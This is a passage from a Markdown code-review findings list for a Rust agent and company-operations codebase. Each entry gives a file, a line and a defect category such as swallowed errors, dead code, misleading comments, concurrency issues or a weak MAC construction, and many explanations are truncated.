- [5060](src/company_os/http_companies.rs:5060) **swallowed-error**: A failed fetch of the prior 20 thread messages is silently treated as "no history," so an existing conversation thread loses its context for the model on a transient DB error with no signal returned to the caller or logged as a failure.
- [5188](src/company_os/http_companies.rs:5188) **swallowed-error**: The typed-controller diagnostic system message insert into chat_thread_messages discards its error, so a failed write silently drops that log entry from the thread transcript with no signal anywhere.

### `src/company_os/http_onboarding.rs`

- [737](src/company_os/http_onboarding.rs:737) **copy-paste**: This unconditionally appends a second 'refund' policy rule (amount_min=0.0) whenever the transcript mentions "refund", even for verticals (e.g. ecommerce) whose template_defaults already contains its own 'refund' rule with a different amount_min (100.0); normalize_onboarding_draft's dedup key includes amount_min/amoun…

### `src/company_os/http_ops.rs`

- [1194](src/company_os/http_ops.rs:1194) **copy-paste**: This entry duplicates an identical MutationRoutePattern already registered earlier in the same static HANDLER_OWNED_ADMISSION_ROUTES array at line 1047; likewise agent-channels/*/members (lines 1048 and 1165), agent-channels/*/messages (lines 1049 and 1166), and external-adapter/wake (lines 1050 and 1356) are each reg…
- [3904](src/company_os/http_ops.rs:3904) **dead-code**: Repo-wide grep (snapshot src/ and live repo crates/, tests/, benches/, and everywhere else) finds zero callers of this ~430-line function; it is truly unreachable. Its own comment ('retained temporarily for source-level comparison and old-row reconciliation tests') is false — no test file references 'old-row reconcili…

### `src/company_os/http_tasks.rs`

- [5292](src/company_os/http_tasks.rs:5292) **security**: sign_handoff_action computes the handoff action-token MAC as SHA256(secret || "|" || payload_json || "|" || decision) instead of a proper keyed MAC (HMAC-SHA256); Hash(secret||message) is the textbook Merkle-Damgard length-extension anti-pattern rather than a sound keyed construction, even though today's verifier reco…

### `src/company_os/http_worker.rs`

- [4030](src/company_os/http_worker.rs:4030) **magic-constant**: Every other feature flag in this file (company_worker_retrieval_delegation_playbook_enabled, company_worker_supervisor_playbook_enabled) disables on any of "0"/"false"/"no"/"off", but this one only disables on the exact string "0". An operator who sets HSM_CODEGRAPH_ENABLED=false expecting to disable the codegraph blo…
- [7846](src/company_os/http_worker.rs:7846) **magic-constant**: Casting the millisecond duration to i32 wraps silently for any run lasting longer than about 24.8 days, corrupting the persisted latency_ms trace stat rather than saturating or surfacing an error for such a run.
- [8045](src/company_os/http_worker.rs:8045) **swallowed-error**: The task_completed governance event that feeds the activity feed is fired with its Result discarded and no error log, unlike the sibling record_governance_refusal helper (line ~4744-4763) which explicitly tracing::warn!s on the same class of insert failure; a transient DB error here silently drops the completion recei…

### `src/company_os/http_worker/tests.rs`

- [2200](src/company_os/http_worker/tests.rs:2200) **misleading**: The test name and the surrounding comment concept promise a stale-generation-after-redispatch scenario, but the body never redispatches or mints a new dispatch generation/lease reclaim — it calls settle_native_worker_run twice with the exact same `identity` and asserts the second (content-mismatched) terminal replay i…

### `src/company_os/intelligence_signals.rs`

- [200](src/company_os/intelligence_signals.rs:200) **swallowed-error**: The governance_events insert for 'escalation_carried_out' has its Result discarded with `let _ =`, so if it fails the escalation task is still created and the surrounding transaction still commits with no audit receipt. This silently breaks the ledger invariant (emphasized elsewhere in this codebase) that every escala…
- [221](src/company_os/intelligence_signals.rs:221) **swallowed-error**: The UPDATE that links the new task back onto intelligence_signals.composed_task_id is fire-and-forget; if it fails, the signal row is left permanently unlinked from the task it produced with no error, log, or retry. Any downstream reporting or join on composed_task_id will silently miss this escalation.

### `src/company_os/investor_demo.rs`

- [265](src/company_os/investor_demo.rs:265) **misleading**: The embedded demo pack manifest's supported_tasks/risk_levels advertise 'prepare_board_minutes' and 'prepare_proposal', neither of which is an actual sandbox action, while omitting 'prepare_document' which IS in WORKFLOW_IDS and produces the same board-minutes preview. The manifest metadata is stale relative to the re…

### `src/company_os/markdown_toc.rs`

- [8](src/company_os/markdown_toc.rs:8) **misleading**: Any trimmed line beginning with '#' is treated as a markdown heading, with no awareness of fenced code blocks and no requirement of a space after the '#', so shell shebangs, hashtag-style text, or '#'-prefixed code comments inside a company's context_markdown get surfaced as bogus TOC bullets.

### `src/company_os/mcp_transport.rs`

- [222](src/company_os/mcp_transport.rs:222) **logic-error**: `line` includes the trailing `\n` delimiter consumed by `read_until`, so a legitimate stdio line whose content is exactly MCP_MAX_RESULT_BYTES bytes (excluding the newline) has line.len() == MCP_MAX_RESULT_BYTES + 1 and is spuriously rejected as over-bound. The doc comment and module header claim every stdio line is "…

### `src/company_os/memory_review.rs`

- [255](src/company_os/memory_review.rs:255) **swallowed-error**: The best-effort audit-log insert recording a memory-review refusal (self-review, anonymous caller, stale parent, etc.) is discarded with `let _ =` and no fallback logging on failure, unlike comparable discarded writes elsewhere in this codebase that at least `tracing::warn!`; a transient DB error here silently loses t…

### `src/company_os/news_digest_generation.rs`

- [558](src/company_os/news_digest_generation.rs:558) **swallowed-error**: If the mutex is poisoned (a prior panic while holding the lock), the generation receipt (latency/token/cache metadata surfaced to the caller) is silently dropped with no log line, so the caller sees a None receipt with no indication that a panic occurred rather than an absent receipt by design.

### `src/company_os/onboarding_contracts.rs`

- [163](src/company_os/onboarding_contracts.rs:163) **logic-error**: find_contract indexes contracts[0] with no emptiness check, so any future caller that passes an empty slice (validate_contracts is not enforced by the type system) panics instead of returning a typed error; currently safe only because every caller sources from load_contracts_hot(), which itself bails on an empty direc…

### `src/company_os/operator_utilities.rs`

- [498](src/company_os/operator_utilities.rs:498) **slop**: The test iterates the exact same literal list it then matches against via `matches!`, so it is a tautology that passes no matter what the real router match arm (in get_operator_utility) looks like; it can never catch a regression where the router's whitelist and this list diverge.

### `src/company_os/patch_registry.rs`

- [29](src/company_os/patch_registry.rs:29) **dead-code**: Documented as the policy list of scopes that must never be applied without human review, but it is never referenced anywhere in the codebase (only `#[allow(dead_code)]` suppresses the warning), so nothing actually prevents `system_policy`/`access_control` patches from following the same unenforced canary path as every…

### `src/company_os/reading_generation/tests.rs`

- [224](src/company_os/reading_generation/tests.rs:224) **misleading**: The test name promises coverage of the 'exact projection model' check (generate_reading_with_runtime's `executor.model != context.projection.model_id` guard, reading_generation.rs ~line 197), but the body only exercises ReadingPlanRuntimeExecutor::new's deadline bounds; that mismatch branch is never invoked anywhere i…

### `src/company_os/region_runtime.rs`

- [648](src/company_os/region_runtime.rs:648) **swallowed-error**: On event_seq overflowing i64, this silently clamps to the sentinel i64::MAX and persists it, whereas the sibling snapshot_region_replay (a few lines later, line ~723) correctly returns a protocol error for the identical overflow condition — an inconsistent, silently-lossy fallback instead of failing closed like the re…

### `src/company_os/reputation.rs`

- [255](src/company_os/reputation.rs:255) **swallowed-error**: record_reputation_event discards the Result of the INSERT entirely, so a failure to persist a reputation/governance event (e.g. a schema mismatch or transient DB error) is invisible to callers and operators with no log line.

### `src/company_os/reputation_outbox.rs`

- [44](src/company_os/reputation_outbox.rs:44) **swallowed-error**: If Client::builder().build() ever fails, this silently falls back to a default reqwest Client that does NOT have redirect::Policy::none() applied, so a redirect-hardening control meant to stop the x-api-key header from following an attacker-controlled redirect would be dropped with no error or log.
- [55](src/company_os/reputation_outbox.rs:55) **swallowed-error**: Any JSON parse error on a successful (2xx) response is swallowed via .ok(), and the row is still marked delivered_at=NOW() with delivery_receipt_id=NULL, so a malformed success response silently loses the delivery receipt evidence instead of being treated as a delivery to retry or investigate.

### `src/company_os/reputation_v1.rs`

- [373](src/company_os/reputation_v1.rs:373) **swallowed-error**: Same pattern as reputation.rs::record_reputation_event: record_event discards the INSERT's Result, so a persistence failure for a reputation decision event is silent.

### `src/company_os/review_calibration_store.rs`

- [1046](src/company_os/review_calibration_store.rs:1046) **dead-code**: In get_handbook_revision_search, handbook_revision_chunks_tx is called twice (lines 1046 and 1077) purely for its side-effect NOT_FOUND check; each call executes a full SELECT of chunk_index/content/content_digest for every chunk of the revision and the returned Vec is discarded both times. This is a real (non-trivial…

### `src/company_os/rlm_repl.rs`

- [1679](src/company_os/rlm_repl.rs:1679) **misleading**: rlm_executor_step_log prints a 1-based "step=" number for the human-readable log_append, while the persisted step receipt (rlm_step_receipt_payload, same `step`) and the ToolCall/ToolResult event call_ids (emit_rlm_step_tool_events, format!("rlm-step-{step}-tool-{index}")) for that exact same loop iteration use the ra…

### `src/company_os/runtime_mesh.rs`

- [145](src/company_os/runtime_mesh.rs:145) **magic-constant**: The 60-second online window is hardcoded here and duplicated again in two SQL literals (`interval '60 seconds'`, lines ~270 and ~342) in this same file instead of referencing `DAEMON_OFFLINE_AFTER_SECS` already defined for the same purpose in runtime_daemons.rs. A future change to the daemon offline threshold would si…
- [229](src/company_os/runtime_mesh.rs:229) **dead-code**: This function (and its own pick_executor_daemon lookup / 409 'no online executor daemon' path) has zero callers anywhere in this crate; the preceding comment claims 'the focused mesh tests exercise it directly' but this file's tests call dispatch_task_inner directly and never reference dispatch_task_to_executor. Becau…

### `src/company_os/runtime_policy_apply.rs`

- [140](src/company_os/runtime_policy_apply.rs:140) **misleading**: The function's doc comment states 'malformed policy is an admission error instead of silently falling back to ambient process configuration,' but a wrong-typed max_depth or max_tree_spawns value (e.g. a JSON string instead of a number) is silently treated as absent via `unwrap_or` rather than rejected, unlike `enabled…

### `src/company_os/scenario_lab.rs`

- [1006](src/company_os/scenario_lab.rs:1006) **swallowed-error**: If the SAVEPOINT rollback itself fails (not just the snapshot read it is cleaning up after), the error is discarded here; the outer transaction can be left in whatever state the failed rollback left it in, and the next statement on tx then fails with an unrelated Postgres error instead of surfacing this rollback failu…

### `src/company_os/snapshot_service.rs`

- [138](src/company_os/snapshot_service.rs:138) **concurrency**: Two concurrent create_snapshot calls for the same (company, workflow, source_system) both compute the next version via MAX+1 with no lock; the unique index on (company_id, workflow, source_system, version) stops silent corruption but the losing request fails with a raw 23505 constraint-violation 500 instead of being s…

### `src/company_os/store_promotion.rs`

- [190](src/company_os/store_promotion.rs:190) **swallowed-error**: A failed EXISTS query for the already-promoted dedupe check is silently treated as "not yet promoted" via unwrap_or(false) instead of surfacing the DB error; the identical pattern repeats at line 388 in import_ladybug_bundle.

### `src/company_os/trace2skill_bridge.rs`

- [78](src/company_os/trace2skill_bridge.rs:78) **logic-error**: This fallback failure-text check requires the text NOT contain "exit code 0" anywhere; if a multi-step tool output reports one successful sub-step ("...exit code 0...") alongside a later nonzero exit code in the same text blob, this term alone would (incorrectly) not flag the step as failed, though in most real output…
- [152](src/company_os/trace2skill_bridge.rs:152) **logic-error**: A bare substring match on the word "endpoint" (with no error signal required) classifies almost any tool output that merely mentions an endpoint as `stale_endpoint`, and because this check runs before the `timeout` check further down, a genuine timeout whose message happens to mention "endpoint" is misclassified as st…

### `src/company_os/trace_derivation_reconciler.rs`

- [350](src/company_os/trace_derivation_reconciler.rs:350) **magic-constant**: The outer `LEAST(300, ...)` cap is unreachable dead weight: the inner `LEAST(attempt_count, 8)` already bounds the shift exponent to 8, so `1 << x` never exceeds 256, which is always less than 300. The effective max backoff is silently 256s, not the apparently-intended 300s.

### `src/company_os/trace_router.rs`

- [778](src/company_os/trace_router.rs:778) **dead-code**: Given tools = tool_step_count.max(total_tool_calls as i32) is always non-negative at the function's only call site, the three preceding branches (success&&tools==0, tools>0, outcome!=success) already exhaust every reachable combination, so this final fallback arm of label_from_unified_record can never execute.
- [1734](src/company_os/trace_router.rs:1734) **dead-code**: The two preceding require_trace_router_eval_tx calls already require the same eval run's stored summary.evaluation_kind to equal "held_out" and then "bounded_canary" respectively; one eval_runs row can never satisfy both literal values at once, so if the two ids were equal one of those two calls would already have fai…

### `src/company_os/trigger_delivery.rs`

- [644](src/company_os/trigger_delivery.rs:644) **dead-code**: WebhookDeliverBody has `secret: Option<String>` as a named field alongside `#[serde(flatten)] event: Value`; serde consumes a top-level "secret" key into the named field before flattening the remainder, so a top-level "secret" can never simultaneously appear inside `body.event`. This fallback branch is therefore unrea…

### `src/company_os/ttsr.rs`

- [591](src/company_os/ttsr.rs:591) **dead-code**: This branch is only reached when evidence.update.as_ref() is None, but validate_round() (which computed evidence_validation from the same evidence) already returns Err(InvalidEvidence("TTSR round has no ephemeral policy update")) as its first check in that exact case, so `.err()` is always Some and the unwrap_or_else …

### `src/company_os/ttsr_runtime/http.rs`

- [163](src/company_os/ttsr_runtime/http.rs:163) **magic-constant**: The exact length 42 is asserted with no comment tying it to the broker's slug-generation format (e.g. "workspace-" + 32 hex chars); if that format ever gains or loses a character elsewhere in the codebase, every legitimate enqueue request would start failing this check with an opaque 'invalid TTSR request identity' er…
- [367](src/company_os/ttsr_runtime/http.rs:367) **swallowed-error**: If trainer_revision (u64) exceeds i64::MAX, the conversion silently substitutes the sentinel i64::MAX into the persisted row instead of rejecting the request, so the stored trainer_revision would silently diverge from the value actually used for admission/resolution logic rather than failing closed.

### `src/company_os/ttsr_runtime/worker.rs`

- [636](src/company_os/ttsr_runtime/worker.rs:636) **swallowed-error**: The result of the best-effort ledger.record_failure_text call is discarded with `let _ =` (repeated identically at lines 644-647 for the heartbeat-timeout branch), so if this durable-ledger write itself fails, the governance audit trail never gets a 'failed' event recorded for the execution-authority-lost/heartbeat-ti…

### `src/company_os/vcs_backend.rs`

- [70](src/company_os/vcs_backend.rs:70) **dead-code**: WorkspaceIdentity::path_under has no caller anywhere in the repository outside this file's own test module (all 4 usages are in #[cfg(test)] tests); production code paths use provision_under (which validates) or manually join+validate the slug instead.

### `src/company_os/vcs_broker.rs`

- [1241](src/company_os/vcs_broker.rs:1241) **concurrency**: `acceptance_barrier` is an `async fn` that performs blocking `std::fs` I/O (file creation/`sync_all`, and this `symlink_metadata` poll every 5ms for up to 30s) directly on the tokio task instead of via `spawn_blocking`, contradicting the file's own documented rationale at lines 269-280 for why blocking socket/file I/O…
- [3018](src/company_os/vcs_broker.rs:3018) **logic-error**: Uses `.unwrap()` on `Path::file_name()` (also at line 3026) instead of the `ok_or_else` pattern this same file uses for the identical purpose in `direct_child_c_string`, so an unexpected empty/root path here would panic the broker daemon on a live request instead of returning a normal `Result` error.

### `src/company_os/work_package_api.rs`

- [2960](src/company_os/work_package_api.rs:2960) **misleading**: This literal scope string (also reused verbatim at line 3053) is passed to governance_context_tx, which looks up a matching delegation for it, but it is not one of the SCOPE_* constants in known_scopes(), and create_delegation refuses to grant any delegation for a scope outside that list. So the delegation field on ev…
- [7115](src/company_os/work_package_api.rs:7115) **copy-paste**: At sub-delegation depth 4 (and the deliberately-refused depth-5 attempt) the grantor display name passed into the test's grant() helper is the literal string "deeper" instead of the actual agent name at that position in the chain (e.g. "deep3"), so the resulting row's denormalized `grantor` text column never matches a…

### `src/company_os/workflow_economics/pilot_metrics.rs`

- [115](src/company_os/workflow_economics/pilot_metrics.rs:115) **dead-code**: This public method is never called anywhere in src/, crates/, tests/, or benches/, and it unconditionally returns `true` for every PilotMetric variant, so it carries no actual per-metric information despite the doc comment implying direction varies by metric.

### `src/company_os/workflow_economics/value_procurement.rs`

- [232](src/company_os/workflow_economics/value_procurement.rs:232) **logic-error**: Signed and Rejected share the same stage_rank, so summarize_procurement's ordering_valid check (`stage_rank(pair[0]) <= stage_rank(pair[1])`) cannot detect a contradictory sequence such as Signed followed later by Rejected or vice versa — both orders trivially satisfy the non-decreasing check because the ranks tie, so…

### `src/company_os/workflow_state.rs`

- [418](src/company_os/workflow_state.rs:418) **swallowed-error**: A failed COUNT query for child_count is silently converted to 0, so a transient DB error is reported to the client as "this workflow has no children" instead of surfacing the failure.

### `src/company_os/workspace_catalog.rs`

- [3257](src/company_os/workspace_catalog.rs:3257) **swallowed-error**: A failed COUNT(*) of active agents is silently treated as 0 rather than surfaced as an error, which skews the size_tier inference (agents_total <= 4 => "solo") to the smallest tier on a transient DB failure instead of failing the request.

### `src/company_os/workspace_effect.rs`

- [941](src/company_os/workspace_effect.rs:941) **misleading**: In execute_read's non-UTF8 branch, the reported byte count comes from metadata() captured before the read instead of bytes.len(), the actual number of bytes just read and base64-encoded (which the UTF-8 branch above correctly uses). If the file's size changes in the gap between the stat and the read, the reported 'byt…
- [1275](src/company_os/workspace_effect.rs:1275) **copy-paste**: post_digest is computed from the same source_bytes variable as source_digest on the line above, duplicating the same call under a different name rather than reflecting anything about the file's post-rename state. It is correct only because fs::rename never changes file bytes; the duplicate computation is dead weight a…

### `src/company_os/workspace_files.rs`

- [1516](src/company_os/workspace_files.rs:1516) **magic-constant**: MAX_WRITE_BYTES (2 MiB) only gates the plain-text `content` path; a caller using `content_base64` instead is checked only against the much larger MAX_UPLOAD_BYTES (12 MiB) at line 1524, so this 'write' endpoint silently allows payloads six times its own named write limit whenever the content is base64-encoded.

### `src/company_os/workspace_hashline.rs`

- [178](src/company_os/workspace_hashline.rs:178) **dead-code**: apply_hashline_edit and snapshot_for_edit (line 151) have no callers anywhere in the codebase outside this file's own #[cfg(test)] module; every production caller (rlm_tools_bridge.rs, workspace_effect.rs) instead goes through governed_write/governed_edit, whose *_locked internals reimplement the same snapshot+apply f…

### `src/conductor.rs`

- [546](src/conductor.rs:546) **dead-code**: tick_as_workflow has no caller anywhere in the repo; it is a harmless pass-through to tick(), kept only per its own comment as a placeholder for future workflow composition.
- [591](src/conductor.rs:591) **stub-or-fake**: chat_and_act is unused anywhere in the repo (no caller in src/, crates/, tests/, benches/); its body ignores the passed world entirely and just echoes 'Acknowledged: {msg}' back through the callback instead of doing any chat completion or action, so it would silently fake success if ever wired up.

### `src/consensus.rs`

- [217](src/consensus.rs:217) **misleading**: The doc comment describes a size-dependent branch (normal approximation vs. a mean-2*std fallback) but lower_bound_95 has no such conditional and always computes mean - 1.96*std regardless of sample size.

### `src/console/trail_tail.rs`

- [89](src/console/trail_tail.rs:89) **dead-code**: Unreachable given the code's own invariant: any newline found this iteration must lie in the newly-read take<=chunk bytes (the carried-over pending tail is always newline-free by construction), and every caller sets chunk<=max_line_bytes, so index can never exceed max_line_bytes; the real oversized-line guard is the s…

### `src/council/llm_deliberation.rs`

- [122](src/council/llm_deliberation.rs:122) **dead-code**: to_evict is built via min_by_key().map(...).into_iter().collect(), which can only ever contain 0 or 1 entries, so the subsequent .take(self.max_entries / 10) intended to evict up to 10% of the cache in one pass never evicts more than a single entry regardless of max_entries.
- [315](src/council/llm_deliberation.rs:315) **dead-code**: LLMDebateCouncil::cache_stats field is initialized to CacheStats::default() in every constructor and is never written to anywhere else in the file, so the public cache_stats() accessor always returns the zeroed default no matter how the debate proceeds.

### `src/council/simple.rs`

- [192](src/council/simple.rs:192) **dead-code**: _reject_weight accumulates the total weight of Reject votes across the loop but is never read anywhere afterward — the underscore prefix silences the compiler warning but the computation itself is fully discarded.

### `src/creds/broker.rs`

- [257](src/creds/broker.rs:257) **swallowed-error**: If the persisted expires_at (or created_at) string fails to parse as RFC3339 — e.g. DB corruption — the code silently substitutes the current time instead of surfacing an error, masking corruption of a field that directly drives session/TTL security decisions.

### `src/creds/scanner.rs`

- [241](src/creds/scanner.rs:241) **misleading**: The module doc (line 5) describes insecure-permission findings as being about 'world-readable files that contain secrets', but the code flags every scanned file with group/other-read bits set regardless of whether any secret pattern was actually found in it.

### `src/creds/skill_gen.rs`

- [251](src/creds/skill_gen.rs:251) **logic-error**: When the very first word of a wrapped segment already exceeds width, current.trim_start() (empty) never equals word, so the condition pushes the still-empty current buffer as a spurious blank line before starting the new line with that word.

### `src/creds/vault.rs`

- [65](src/creds/vault.rs:65) **dead-code**: ImportStats::skipped is never incremented anywhere in import() — every entry is classified as either inserted or updated — so this field always reports 0 even though its presence implies some imports can be skipped.

### `src/database.rs`

- [484](src/database.rs:484) **misleading**: This comment introduces a CREATE TABLE for dspy_traces, not skill_hires — the real skill_hires table is created later (line ~545) — indicating the comment was left behind when the DSPy tables were inserted above the skill_hires block, which will mislead anyone editing this schema block.

### `src/dks/stigmergic_entity.rs`

- [249](src/dks/stigmergic_entity.rs:249) **logic-error**: When positions.len() == 1, saturating_sub(2) yields 0, so `previous` resolves to the same single position as `current`; create_trail then builds a "trail" hyperedge with two identical participants instead of returning None for the (comment-documented) case where there is no distinct previous position.
- [454](src/dks/stigmergic_entity.rs:454) **dead-code**: update_cognitive_state — the only place that mutates cognitive_state internally — only ever assigns Avoiding, Exploiting, or Exploring; CognitiveState::Cooperating and ::Signaling are never constructed anywhere in src/ (confirmed by grep), so the corresponding match arms in act_stigmergic (reinforce_cooperation and si…

### `src/email/ladybug_storage.rs`

- [143](src/email/ladybug_storage.rs:143) **dead-code**: store_email builds a full Belief struct (including two redundant derive_hierarchy calls) and a _belief_id, both prefixed with underscore and never persisted or used anywhere — the belief is discarded immediately, so despite the surrounding comments ("Convert email to a belief for storage", "Create belief") no belief i…

### `src/eval/compounding.rs`

- [376](src/eval/compounding.rs:376) **misleading**: `run_compounding_agent` always reports `total_prompt_tokens: 0` for every epoch, whereas the sibling `run_compounding` path (line 264) reports the real value from `m.total_prompt_tokens()`. Any CSV/table consumer reading the `prompt_tokens` column from the real-agent compounding run will always see 0 regardless of act…

### `src/eval/metrics.rs`

- [583](src/eval/metrics.rs:583) **copy-paste**: Both format arguments are the same field (`llm_http_requests_delta`) printed twice — once as if it were a percentage and again as the 'extra reqs' count — unlike every other row in this report which pairs a percent delta with a separate absolute value, indicating a copy-paste that dropped the intended percentage field.

### `src/eval/tasks.rs`

- [1](src/eval/tasks.rs:1) **misleading**: The module doc (and the matching ASCII diagram in eval/mod.rs, 'SE×5 · DS×5 · Biz×5 · Research×2 · Stress×2') claims 20 tasks, but `load_eval_suite()` actually defines 19 tasks and the file's own test `test_suite_has_expected_task_count` asserts `suite.len() == 19`.

### `src/fs_atomic.rs`

- [46](src/fs_atomic.rs:46) **concurrency**: On non-unix platforms the fallback path removes the destination file and then renames into place as two separate operations, so a reader in that narrow window can see neither the old nor the new file, contradicting the module's "atomic file writes" doc comment (the unix path via rename() is genuinely atomic).

### `src/harness/anti_sycophancy.rs`

- [102](src/harness/anti_sycophancy.rs:102) **dead-code**: Every path through the for-loop (accept, low-risk, or the r+1>=max check on the very last iteration) overwrites stopped_reason before any break, and the loop can never exit without hitting one of those breaks, so this initial value is unreachable dead code that never appears in a returned AntiSycophancyRunResult.

### `src/harness/correction_detection.rs`

- [123](src/harness/correction_detection.rs:123) **logic-error**: Several patterns explicitly grouped under named categories in CORRECTION_PATTERNS ("the experiment gate", "the experiment name", "use the", "it's actually", "it is actually", "you need to", "no, ") have no corresponding arm in classify_correction, so a correction matched on any of them silently falls through to the ge…

### `src/harness/executable_memory.rs`

- [470](src/harness/executable_memory.rs:470) **misleading**: This test is named/commented as proving priority-based firing order, but it only passes because the higher-priority rule happens to be registered last and both rules unconditionally overwrite the same key (last-write-wins); since evaluate() never actually sorts by priority, the test would still pass with priority hand…

### `src/harness/permissions.rs`

- [362](src/harness/permissions.rs:362) **logic-error**: union() is documented to expand permissions, but chaining allowed_hosts/readable_env means that if one side is empty ("all allowed") and the other lists specific values, the union becomes the specific (narrower) list instead of staying unrestricted — the opposite of "union expands permissions"; same pattern for readab…

### `src/harness/step_counter.rs`

- [70](src/harness/step_counter.rs:70) **misleading**: `StepRecord.duration_ms` is unconditionally hardcoded to 0 in `record_step` and is never updated with the step's actual elapsed time anywhere in this file, so any consumer of `StepCounter::history()` that inspects `duration_ms` for timing/perf purposes will always see zero regardless of real duration.

### `src/honcho/user_representation.rs`

- [186](src/honcho/user_representation.rs:186) **logic-error**: The gate for overwriting communication_style compares the patch's per-message communication_style_confidence against self.confidence, which is the aggregate mean confidence across all goals/frustrations/preferences/traits — two unrelated quantities, since there is no persisted 'prior communication-style confidence' fi…

### `src/hyper_stigmergy.rs`

- [2408](src/hyper_stigmergy.rs:2408) **security**: escape_cypher_value 'escapes' a value for the embedded Cypher-like query language by replacing every single quote with a space, which silently corrupts the value's content (e.g. a task_key containing a quote is mangled, not safely quoted or rejected) rather than truly escaping it. This is used to interpolate task_key …
- [4107](src/hyper_stigmergy.rs:4107) **swallowed-error**: Unlike save_to_disk, which propagates the Result from EmbeddedGraphStore::save_world, this save() discards it entirely, so a failed persistence write (disk full, I/O error) is silently reported as success to the caller. No call site in the repo currently invokes this exact `HyperStigmergicMorphogenesis::save()` (the o…

### `src/investigation_engine.rs`

- [364](src/investigation_engine.rs:364) **dead-code**: InvestigationEngine::new builds one InvestigationToolRegistry to extract tools for the agent loop (line 350/358) and then constructs a second, separate registry just to populate this struct field; the field is marked #[allow(dead_code)] and is never read anywhere in the file, so the second registry (and its 19 tool-sc…

### `src/lcm/mod.rs`

- [870](src/lcm/mod.rs:870) **logic-error**: When computing archived_tokens for dag.total_tokens bookkeeping, only NodeType::Message contributes its token count; if to_summarize ever contains an earlier CompactionPointer or Summary node (plausible once compaction runs more than once and an old pointer ages out of keep_recent_count), its real tokens are not subtr…

### `src/lcm/operators.rs`

- [331](src/lcm/operators.rs:331) **dead-code**: The 'strict reduction in scope' termination check has an empty body (only comments) so the condition is evaluated and then always ignored; the doc comment claims this guards recursion termination, but no error is raised and no state changes regardless of the outcome.

### `src/lcm/storage.rs`

- [101](src/lcm/storage.rs:101) **concurrency**: SqliteStorage::save_node (and save_dag) do an unsynchronized read-the-whole-file, modify, write-the-whole-file round trip on a &self method with no lock, so two concurrent saves race and one write is silently lost; separately, the type is named 'SqliteStorage' and re-exported at the crate root but uses no SQL database…

### `src/llm/cache.rs`

- [28](src/llm/cache.rs:28) **logic-error**: KvCache::append never increments self.current_len (it is only ever set by trim()/clear()), so this guard against exceeding max_seq_len stays permanently true and the k/v vectors can grow without bound via repeated extend_from_slice calls, defeating the documented sequence-length cap.
- [127](src/llm/cache.rs:127) **misleading**: caches is a plain HashMap<String, KvCache> with no insertion/access-order tracking, so self.caches.keys().next() returns an arbitrary entry, not the oldest one; under memory pressure this can evict an actively-used sequence's cache instead of a stale one, contrary to the comment and the eviction policy the function na…

### `src/llm/engine.rs`

- [39](src/llm/engine.rs:39) **stub-or-fake**: `LlmEngine::generate` (and the `FrankenTorch`/`ModelServer` stack built on it, per `mod.rs`) fabricates a canned echo string instead of performing inference, under a module doc comment ('Production LLM Integration ... Multi-provider LLM client'); confirmed dead in production (main.rs constructs `ModelServer` but only …
- [42](src/llm/engine.rs:42) **logic-error**: Slices `prompt` by raw byte length without checking a UTF-8 char boundary; a prompt longer than 50 bytes containing a multi-byte character straddling that offset panics with 'byte index is not a char boundary'. Currently unreachable (no callers of `LlmEngine::generate`/`FrankenTorch::generate` exist anywhere in src/cr…
- [49](src/llm/engine.rs:49) **misleading**: The two adjacent comments contradict each other: the implementation is a deterministic byte-sum hash, not randomness at all, so the first comment misdescribes what the code actually does.
- [128](src/llm/engine.rs:128) **dead-code**: `StreamingGenerator::next_token` permanently leaks the boxed word on every completed token via `Box::leak`, and the type is never constructed or referenced anywhere in the codebase (grep across src/, crates/, tests/, benches/ found only its own definition) — dead code that would leak memory unboundedly in a hot stream…

### `src/llm/mod.rs`

- [244](src/llm/mod.rs:244) **dead-code**: `ModelServer::add_model`/`process_queue` (and the `FrankenTorch::generate` fake path they drive) are never called anywhere in the codebase — `src/main.rs` only constructs a `ModelServer` and discards a reference to it (`let _ = &self.services.llm_server;`) to silence an unused-field warning, confirming this whole entr…

### `src/llm/tokenizer.rs`

- [41](src/llm/tokenizer.rs:41) **dead-code**: `TokenEncoder`, `ChatTemplate`, `count_tokens`, and `EncodingOptions` are exported from `llm::mod`/`lib.rs` but have zero callers anywhere in the codebase (dead code); even if used, `decode` does not invert `encode` — it just stringifies the numeric hash IDs, so `decode(encode(x)) != x`, contradicting the doc comment …

### `src/loop_main.rs`

- [64](src/loop_main.rs:64) **logic-error**: `tick_interval` is a public, unvalidated `Duration` field; std's Debug format for a Duration near u64::MAX seconds (with nanos) can exceed 24 characters, making `24 - len()` underflow (panics in debug, wraps to a huge usize in release causing a giant allocation) instead of just skipping the padding.

### `src/main.rs`

- [346](src/main.rs:346) **dead-code**: This branch matches the string and returns it completely unchanged, which is exactly what the function's final fallthrough (`trimmed.to_string()`) already does for any unmatched input; the branch has no effect on behavior and can never do anything but what removing it would also do.
- [2153](src/main.rs:2153) **magic-constant**: The comment justifies a numeric constant used in multiple downstream token-accounting calculations by citing an unverifiable screenshot ("user's image") rather than a documented model context window; the very next line computes `_percent_used` and immediately discards it via the underscore-prefixed binding, indicating…
- [2926](src/main.rs:2926) **misleading**: Every other line of this /help string literal ends with `\n\` (newline plus line-continuation) so the next line's leading indentation is stripped by the compiler; this one line omits the trailing `\`, so the raw 17 spaces of indentation from the following source line leak literally into the rendered /help output befor…
- [2944](src/main.rs:2944) **misleading**: Contains an accidental doubled backslash (`\\n`) that Rust parses as an escaped literal backslash followed by 'n', not a newline+continuation; the rendered /help text will show a stray literal "\n" text fragment glued directly before the "/draw" line instead of a clean line break.
- [3788](src/main.rs:3788) **dead-code**: Only `top_edges[0]` is ever read even though up to 3 top-salience edges are collected, so the extra two entries are dead computation; additionally the same single top edge id is force-attached as "evidence" to the first hit of every distinct detected skill regardless of which skill it is, rather than picking a relevan…
- [5086](src/main.rs:5086) **copy-paste**: This exact call with identical arguments is already made once inside the borrowed-session block at line 5069 to update unsafe_tool_events; recomputing it here after the borrow ends is duplicated logic that could silently diverge from the first call if only one site is edited later.
- [5221](src/main.rs:5221) **dead-code**: This flag is hardcoded true with no way to disable it, and the true-branch always `return`s at line 5472, so the entire fallback inline agent loop from line 5475 to 5969 (~500 lines, including its own regex tool-call parser and duplicate system prompt) is permanently unreachable; tool_executor/tool_context (lines 5210…

### `src/mirofish.rs`

- [3111](src/mirofish.rs:3111) **slop**: test_llm_backend_trait_object_size defines an unused inner function and asserts nothing at runtime, so it can never fail. The compile-time dyn-safety check it performs would hold identically as a plain (non-#[test]) function anywhere in the module.

### `src/navigation/indexer.rs`

